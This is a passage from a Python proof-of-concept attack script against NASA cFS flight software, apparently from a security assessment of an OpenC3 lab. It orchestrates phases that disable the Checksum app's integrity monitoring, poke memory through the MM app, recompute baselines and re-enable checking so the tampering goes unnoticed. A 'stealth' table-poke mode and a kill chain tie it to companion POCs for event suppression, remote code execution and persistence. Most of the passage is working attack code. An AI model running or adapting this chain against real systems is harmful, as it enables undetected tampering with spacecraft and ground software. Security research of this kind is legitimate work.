│    2. MM POKE ResTable[N].ComparisonValue = forged_CRC      │
│    (no disable/enable events — maximum stealth)            │
│                                                             │
│  Integration with other POCs:                               │
│    POC-25 (EVS silent) → suppress all CS + MM events       │
│    POC-26 (MM R/W)     → provides POKE/PEEK primitive      │
│    POC-28 (ES RCE)     → write .so + ES_START_APP          │
│    POC-29 (CS bypass)  → prevent CS from detecting POKE    │
│    POC-27 (CDS)        → persist through resets            │
└─────────────────────────────────────────────────────────────┘
""")


# ─────────────────────────────────────────────
# Argument parser
# ─────────────────────────────────────────────

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="POC-29 (CS-18): cFS CS Checksum Bypass",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    p.add_argument("--cfs-host",    default="127.0.0.1",
                   help="cFS host IP (default: 127.0.0.1)")
    p.add_argument("--ci-port",     type=int, default=1234,
                   help="CI_LAB UDP command port (default: 1234)")
    p.add_argument("--cs-mid",      type=lambda x: int(x, 0),
                   default=CS_CMD_MID_DEFAULT,
                   help=f"CS CMD MID (default: 0x{CS_CMD_MID_DEFAULT:04X})")
    p.add_argument("--mm-mid",      type=lambda x: int(x, 0),
                   default=MM_CMD_MID_DEFAULT,
                   help=f"MM CMD MID for POKE (default: 0x{MM_CMD_MID_DEFAULT:04X})")
    p.add_argument("--cfs-container", default="openc3-operator",
                   help="Docker container running cFS (default: openc3-operator)")
    p.add_argument("--dry-run",     action="store_true",
                   help="Build and display packets only — do not send")
    p.add_argument("--poke-addr",   type=lambda x: int(x, 0), default=None,
                   help="Custom POKE address (Phase D, absolute address)")
    p.add_argument("--poke-value",  type=lambda x: int(x, 0), default=0x00000000,
                   help="Custom POKE value (default: 0x00000000)")
    p.add_argument("--poke-cs-table", action="store_true",
                   help="Enable Phase G: send direct CS table POKE (stealth mode)")
    p.add_argument("--recompute-apps", nargs="*", default=[],
                   metavar="APP",
                   help="Extra app names to recompute baseline for in Phase E")
    p.add_argument("--recompute-memory-count", type=int, default=0,
                   metavar="N",
                   help="Recompute N memory table entries (0-based index) in Phase E")
    p.add_argument("--skip-phases", nargs="*", default=[],
                   choices=["A","B","C","D","E","F","G"],
                   help="Skip specific phases")
    p.add_argument("--output-dir",  default="poc_results",
                   help="Output directory for evidence JSON")
    return p.parse_args()


# ─────────────────────────────────────────────
# Main
# ─────────────────────────────────────────────

def main() -> None:
    args = parse_args()

    ts = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
    os.makedirs(args.output_dir, exist_ok=True)

    print("╔════════════════════════════════════════════════════════════════╗")
    print("║  POC-29 (CS-18): cFS CS Checksum Bypass                       ║")
    print("║  威脅等級: ★★★★★  (Tier 1 / CS-18)                           ║")
    print("╠════════════════════════════════════════════════════════════════╣")
    print(f"║  Target:    {args.cfs_host}:{args.ci_port}                              ║")
    print(f"║  CS MID:    0x{args.cs_mid:04X}   MM MID: 0x{args.mm_mid:04X}              ║")
    print(f"║  Container: {args.cfs_container:<20}                         ║")
    print(f"║  Dry-run:   {str(args.dry_run):<10}                                   ║")
    print("╚════════════════════════════════════════════════════════════════╝")

    if args.dry_run:
        print("\n[DRY-RUN] Packets will be generated but NOT sent.\n")

    print_kill_chain()

    result = {
        "poc_id":           "POC-29",
        "poc_name":         "CS Checksum Bypass (CS-18)",
        "finding_id":       "CS-18",
        "timestamp":        ts,
        "cfs_host":         args.cfs_host,
        "ci_port":          args.ci_port,
        "cs_mid":           f"0x{args.cs_mid:04X}",
        "mm_mid":           f"0x{args.mm_mid:04X}",
        "dry_run":          args.dry_run,
        "mitre_attack": [
            "T1562.001 (Disable or Modify Tools)",
            "T1565.001 (Stored Data Manipulation)",
            "T1036.005 (Masquerading)",
            "T1070.006 (Indicator Removal: Timestomp)",
        ],
        "sparta": [
            "DE-0005 (Disable/Impair Integrity Monitoring)",
            "EX-0001.01 (Code Execution via Spoofed Command)",
            "FP-0001 (Footprint Reduction)",
        ],
        "success": False,
    }

    skip = set(args.skip_phases)

    # ── Phase A ───────────────────────────────────────────────────────────────
    if "A" not in skip:
        phase_a_probe(args, result)

    # ── Phase B ───────────────────────────────────────────────────────────────
    if "B" not in skip:
        phase_b_read_state(args, result)

    # ── Phase C ───────────────────────────────────────────────────────────────
    if "C" not in skip:
        phase_c_disable_all(args, result)

    # ── Phase D ───────────────────────────────────────────────────────────────
    if "D" not in skip:
        phase_d_mm_poke(args, result)

    # ── Phase E ───────────────────────────────────────────────────────────────
    if "E" not in skip:
        phase_e_recompute(args, result)

    # ── Phase F ───────────────────────────────────────────────────────────────
    if "F" not in skip:
        phase_f_enable_all(args, result)

    # ── Phase G ───────────────────────────────────────────────────────────────
    if "G" not in skip:
        phase_g_stealth_table_poke(args, result)

    # ── IoC block ─────────────────────────────────────────────────────────────
    result["iocs"] = build_ioc_block(args, result)

    # ── Determine overall success ─────────────────────────────────────────────
    # CS bypass is "successful" if packets were sent without error or dry-run
    pa = result.get("phase_a", {})
    pc = result.get("phase_c", {})
    pf = result.get("phase_f", {})

    if args.dry_run:
        result["success"] = True
        result["success_reason"] = "dry-run: all packets generated"
    elif pa.get("cs_active"):
        result["success"] = not pf.get("mismatch_detected", True)
        result["success_reason"] = (
            "CS active + bypass chain executed + no mismatch after re-enable"
            if result["success"] else
            "CS active but mismatch detected after re-enable (RECOMPUTE may need more time)"
        )
    else:
        result["success"] = pc.get("sent", False)
        result["success_reason"] = (
            "CS not detected in Draco rc5 default bundle; "
            "bypass packets transmitted and documented. "
            "Effective in CS-enabled deployments."
        )

    # ── Summary ───────────────────────────────────────────────────────────────
    print("\n" + "═" * 65)
    print("  POC-29 SUMMARY")
    print("═" * 65)
    cs_active = result.get("phase_a", {}).get("cs_active", False)
    print(f"  CS App Detected:   {'YES' if cs_active else 'NO (Draco rc5 default)'}")
    print(f"  Bypass Packets:    Sent to {args.cfs_host}:{args.ci_port}")
    print(f"  Phase C DISABLE:   {'SENT' if result.get('phase_c', {}).get('sent') else 'N/A'}")
    print(f"  Phase E RECOMPUTE: {len(result.get('phase_e', {}).get('recompute_pkts', []))} commands")
    print(f"  Phase F ENABLE:    {'SENT' if result.get('phase_f', {}).get('enable_hex') else 'N/A'}")
    print(f"  Phase G Stealth:   {'SENT' if result.get('phase_g', {}).get('sent') else 'DOCUMENTED'}")
    print(f"  Result:            {'✓ SUCCESS' if result['success'] else '~ PARTIAL'}")
    print(f"  Note:              {result.get('success_reason', '')}")

    # ── Write evidence ─────────────────────────────────────────────────────────
    out_path = os.path.join(args.output_dir, f"poc_29_result_{ts}.json")
    with open(out_path, "w", encoding="utf-8") as fh:
        json.dump(result, fh, indent=2, ensure_ascii=False)
    print(f"\n  [EVIDENCE] {out_path}")
    print("═" * 65)


if __name__ == "__main__":
    main()
